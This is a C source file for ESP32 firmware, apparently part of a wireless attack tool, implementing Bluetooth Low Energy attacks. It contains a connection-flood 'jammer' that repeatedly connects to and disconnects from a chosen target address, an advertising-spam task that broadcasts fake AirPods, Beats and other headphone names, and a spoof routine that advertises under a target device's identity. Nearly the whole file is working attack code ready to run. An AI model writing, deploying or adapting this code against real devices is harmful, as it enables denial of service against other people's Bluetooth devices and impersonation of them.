#include "attack_common.h"
#include "esp_gap_ble_api.h"
#include "esp_gattc_api.h"
#include "esp_bt_main.h"
#include "esp_log.h"
#include "esp_random.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include <string.h>

static const char *TAG = "BLE_ATK";

static bool s_adv_spam_running = false;
static TaskHandle_t s_adv_spam_task = NULL;
static bool s_spoof_running = false;

// --- BLE Jammer (connection flood) ---
static bool s_jam_running = false;
static TaskHandle_t s_jam_task = NULL;
static esp_gatt_if_t s_gattc_if = 0;
static bool s_gattc_registered = false;
static esp_bd_addr_t s_jam_target;
static bool s_jam_target_set = false;
// Track current connection to close it
static uint16_t s_jam_conn_id = 0;
static bool s_jam_connected = false;

// GATT client callback for jammer
static void gattc_event_handler(esp_gattc_cb_event_t event, esp_gatt_if_t gattc_if,
                                 esp_ble_gattc_cb_param_t *param)
{
    switch (event) {
    case ESP_GATTC_REG_EVT:
        ESP_LOGI(TAG, "GATTC registered, gattc_if=%d", gattc_if);
        s_gattc_if = gattc_if;
        break;

    case ESP_GATTC_OPEN_EVT:
        if (param->open.status == ESP_GATT_OK) {
            s_jam_conn_id = param->open.conn_id;
            s_jam_connected = true;
            ESP_LOGI(TAG, "JAM: connected conn_id=%d", s_jam_conn_id);
            // Immediately disconnect to free up the slot for next connection
            esp_ble_gap_disconnect(s_jam_target);
        } else {
            s_jam_connected = false;
        }
        break;

    case ESP_GATTC_CLOSE_EVT:
        s_jam_connected = false;
        break;

    case ESP_GATTC_DISCONNECT_EVT:
        s_jam_connected = false;
        break;

    default:
        break;
    }
}

// Jammer task: repeatedly connect and disconnect to flood the target
static void jam_task(void *pvParameters)
{
    ESP_LOGI(TAG, "BLE jam (connection flood) started");

    // Register GATT client app if not already
    if (!s_gattc_registered) {
        esp_err_t ret = esp_ble_gattc_app_register(0);
        if (ret != ESP_OK) {
            ESP_LOGE(TAG, "GATTC app register failed: %s", esp_err_to_name(ret));
        } else {
            s_gattc_registered = true;
        }
        // Wait for registration callback
        vTaskDelay(pdMS_TO_TICKS(500));
    }

    while (s_jam_running) {
        if (s_jam_target_set && s_gattc_if != 0) {
            // Open connection to target (is_direct = true)
            esp_err_t ret = esp_ble_gattc_open(s_gattc_if, s_jam_target,
                                                 BLE_ADDR_TYPE_PUBLIC, true);
            if (ret == ESP_OK) {
                g_attack.packets_sent++;
            }
            // Wait briefly for connection attempt, then disconnect
            vTaskDelay(pdMS_TO_TICKS(50));

            // Force disconnect if still connected
            if (s_jam_connected) {
                esp_ble_gap_disconnect(s_jam_target);
                vTaskDelay(pdMS_TO_TICKS(30));
            }
        }
        // Small delay between flood attempts
        vTaskDelay(pdMS_TO_TICKS(20));
    }

    // Cleanup: disconnect if still connected
    if (s_jam_connected) {
        esp_ble_gap_disconnect(s_jam_target);
    }

    ESP_LOGI(TAG, "BLE jam ended, attempts: %lu", g_attack.packets_sent);
    s_jam_task = NULL;
    vTaskDelete(NULL);
}

// Random device names for spam
static const char *s_fake_names[] = {
    "AirPods", "AirPods Pro", "AirPods Max", "AirPods Gen2", "AirPods Gen3",
    "Beats", "Beats Pro", "Powerbeats", "Beats Solo", "Beats Studio",
    "Galaxy Buds", "Buds Pro", "Buds Live", "Pixel Buds", "JBL Flip",
    "Bose QC", "Sony WH", "Jabra", "Plantronics", "Bose Soundlink",
};
#define NUM_FAKE_NAMES (sizeof(s_fake_names) / sizeof(s_fake_names[0]))

// Build a minimal BLE advertisement with a local name
static void build_adv_data(uint8_t *adv, uint8_t *adv_len, const char *name)
{
    int name_len = strlen(name);
    int off = 0;

    // Flags (LE General Discoverable, BR/EDR not supported)
    adv[off++] = 0x02;  // length
    adv[off++] = 0x01;  // type: flags
    adv[off++] = 0x06;  // LE General Discoverable + BR/EDR not supported

    // Complete Local Name
    adv[off++] = name_len + 1;  // length (includes type byte)
    adv[off++] = 0x09;          // type: Complete Local Name
    memcpy(&adv[off], name, name_len);
    off += name_len;

    *adv_len = off;
}

// Task that rapidly cycles BLE advertising with random names
static void adv_spam_task(void *pvParameters)
{
    ESP_LOGI(TAG, "BLE adv spam started");

    uint8_t adv_data[31];
    uint8_t adv_len;

    while (s_adv_spam_running) {
        // Pick random name
        const char *name = s_fake_names[esp_random() % NUM_FAKE_NAMES];
        build_adv_data(adv_data, &adv_len, name);

        // Set raw advertising data
        esp_err_t ret = esp_ble_gap_config_adv_data_raw(adv_data, adv_len);
        if (ret != ESP_OK) {
            ESP_LOGW(TAG, "config_adv_data_raw failed: %s", esp_err_to_name(ret));
            vTaskDelay(pdMS_TO_TICKS(50));
            continue;
        }

        // Start and stop advertising rapidly
        esp_ble_gap_start_advertising(&(esp_ble_adv_params_t){
            .adv_int_min = 0x20,
            .adv_int_max = 0x40,
            .adv_type = ADV_TYPE_NONCONN_IND,
            .own_addr_type = BLE_ADDR_TYPE_RANDOM,
            .channel_map = ADV_CHNL_ALL,
        });

        vTaskDelay(pdMS_TO_TICKS(20));

        esp_ble_gap_stop_advertising();
        g_attack.packets_sent++;

        vTaskDelay(pdMS_TO_TICKS(10));
    }

    ESP_LOGI(TAG, "BLE adv spam ended, sent %lu", g_attack.packets_sent);
    s_adv_spam_task = NULL;
    vTaskDelete(NULL);
}

esp_err_t ble_attacks_init(void)
{
    // Register GATT client callback for jammer
    esp_ble_gattc_register_callback(gattc_event_handler);
    ESP_LOGI(TAG, "BLE attacks module ready");
    return ESP_OK;
}

esp_err_t ble_attacks_adv_spam_start(uint32_t count)
{
    if (s_adv_spam_running) return ESP_ERR_INVALID_STATE;
    (void)count;  // count not used, runs until stopped

    g_attack.type = ATTACK_BLE_ADV_SPAM;
    g_attack.running = true;
    g_attack.packets_sent = 0;
    s_adv_spam_running = true;

    send_event("attack_status", "\"attack\":\"ble_spam\",\"status\":\"running\"");

    xTaskCreate(adv_spam_task, "ble_spam", 4096, NULL, 10, &s_adv_spam_task);
    return ESP_OK;
}

esp_err_t ble_attacks_adv_spam_stop(void)
{
    if (!s_adv_spam_running) return ESP_OK;
    s_adv_spam_running = false;
    g_attack.running = false;
    g_attack.type = ATTACK_NONE;
    esp_ble_gap_stop_advertising();
    send_event("attack_status", "\"attack\":\"ble_spam\",\"status\":\"stopped\"");
    ESP_LOGI(TAG, "BLE adv spam stopped");
    return ESP_OK;
}

// --- BLE Spoof ---
// Clone a device's advertising data and advertise with their name
static void spoof_task(void *pvParameters)
{
    ESP_LOGI(TAG, "BLE spoof started");

    // Use the target name from g_attack.beacon_ssids[0] (repurposed for spoof name)
    const char *name = g_attack.beacon_ssids[0];
    uint8_t adv_data[31];
    uint8_t adv_len;
    build_adv_data(adv_data, &adv_len, name);

    esp_ble_gap_config_adv_data_raw(adv_data, adv_len);

    esp_ble_gap_start_advertising(&(esp_ble_adv_params_t){
        .adv_int_min = 0x20,
        .adv_int_max = 0x40,
        .adv_type = ADV_TYPE_NONCONN_IND,
        .own_addr_type = BLE_ADDR_TYPE_PUBLIC,
        .channel_map = ADV_CHNL_ALL,
    });

    while (s_spoof_running) {
        vTaskDelay(pdMS_TO_TICKS(1000));
        g_attack.packets_sent++;
    }

    esp_ble_gap_stop_advertising();
    ESP_LOGI(TAG, "BLE spoof ended");
    vTaskDelete(NULL);
}

static int parse_mac(const char *str, uint8_t *mac)
{
    if (!str || strlen(str) < 17) return -1;
    unsigned int m[6];
    if (sscanf(str, "%x:%x:%x:%x:%x:%x", &m[0], &m[1], &m[2], &m[3], &m[4], &m[5]) != 6)
        return -1;
    for (int i = 0; i < 6; i++) mac[i] = (uint8_t)m[i];
    return 0;
}

esp_err_t ble_attacks_spoof_start(const char *addr)
{
    if (s_spoof_running) return ESP_ERR_INVALID_STATE;

    // For spoof, we store the device name in beacon_ssids[0]
    // The frontend sends addr; we look up the name from scan results
    // For simplicity, just use addr as the name if not found
    // The actual name lookup happens on the frontend - it sends "addr" field
    // and we advertise a clone

    uint8_t mac[6];
    if (parse_mac(addr, mac) != 0) {
        // Use a default name
        strncpy(g_attack.beacon_ssids[0], "Spoofed-Device", MAX_SSID_LEN - 1);
    } else {
        // Format as "XX:XX:..." for name
        snprintf(g_attack.beacon_ssids[0], MAX_SSID_LEN,
                 "%02X:%02X:%02X:%02X:%02X:%02X", mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
    }

    g_attack.type = ATTACK_BLE_SPOOF;
    g_attack.running = true;
    g_attack.packets_sent = 0;
    s_spoof_running = true;

    char status[128];
    snprintf(status, sizeof(status), "\"attack\":\"ble_spoof\",\"status\":\"running\",\"addr\":\"%s\"", addr);
    send_event("attack_status", status);

    xTaskCreate(spoof_task, "ble_spoof", 4096, NULL, 10, NULL);
    return ESP_OK;
}

esp_err_t ble_attacks_spoof_stop(void)
{
    if (!s_spoof_running) return ESP_OK;
    s_spoof_running = false;
    g_attack.running = false;
    g_attack.type = ATTACK_NONE;
    send_event("attack_status", "\"attack\":\"ble_spoof\",\"status\":\"stopped\"");
    ESP_LOGI(TAG, "BLE spoof stopped");
    return ESP_OK;
}

// --- BLE Jammer (connection flood / deauth) ---
esp_err_t ble_attacks_jam_start(const char *addr)
{
    if (s_jam_running) return ESP_ERR_INVALID_STATE;

    uint8_t mac[6];
    if (parse_mac(addr, mac) != 0) {
        ESP_LOGE(TAG, "JAM: Invalid BLE address: %s", addr ? addr : "NULL");
        return ESP_ERR_INVALID_ARG;
    }

    memcpy(s_jam_target, mac, 6);
    s_jam_target_set = true;
    s_jam_connected = false;

    g_attack.type = ATTACK_BLE_JAM;
    g_attack.running = true;
    g_attack.packets_sent = 0;
    s_jam_running = true;

    char status[128];
    snprintf(status, sizeof(status), "\"attack\":\"ble_jam\",\"status\":\"running\",\"addr\":\"%s\"", addr);
    send_event("attack_status", status);

    xTaskCreate(jam_task, "ble_jam", 4096, NULL, 10, &s_jam_task);
    return ESP_OK;
}

esp_err_t ble_attacks_jam_stop(void)
{
    if (!s_jam_running) return ESP_OK;
    s_jam_running = false;
    g_attack.running = false;
    g_attack.type = ATTACK_NONE;
    s_jam_target_set = false;

    // Disconnect if still connected
    if (s_jam_connected) {
        esp_ble_gap_disconnect(s_jam_target);
    }

    send_event("attack_status", "\"attack\":\"ble_jam\",\"status\":\"stopped\"");
    ESP_LOGI(TAG, "BLE jam stopped");
    return ESP_OK;
}
